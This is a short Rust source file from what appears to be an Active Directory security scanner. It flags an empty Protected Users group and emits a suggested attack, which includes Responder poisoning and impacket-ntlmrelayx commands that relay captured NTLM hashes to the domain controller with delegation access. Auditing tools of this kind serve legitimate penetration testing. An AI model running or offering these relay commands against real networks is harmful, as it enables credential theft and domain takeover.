use super::*;

pub(super) fn append(result: &ScanResult, dc: &str, suggestions: &mut Vec<AttackSuggestion>) {
    // Protected Users empty (from l3 result, before l5 is available)
    if result.l5.is_none() && result.protected_users.is_empty() {
        suggestions.push(AttackSuggestion {
            id:       "protected-users-empty",
            title:    "Protected Users group empty - privileged accounts exposed to NTLM/RC4",
            severity: "MEDIUM",
            tool:     "nxc / Responder",
            command:  format!(
                "# All privileged accounts are NTLM-downgrade-able:\nResponder -I eth0 -wPv\n\
                 # Then relay captured hashes:\nimpacket-ntlmrelayx -t ldaps://{dc} -wh attacker --delegate-access",
                dc = dc
            ),
            why:      "No accounts in Protected Users - NTLM relay, RC4 downgrade, and delegation attacks work against all users".into(),
        });
    }
}
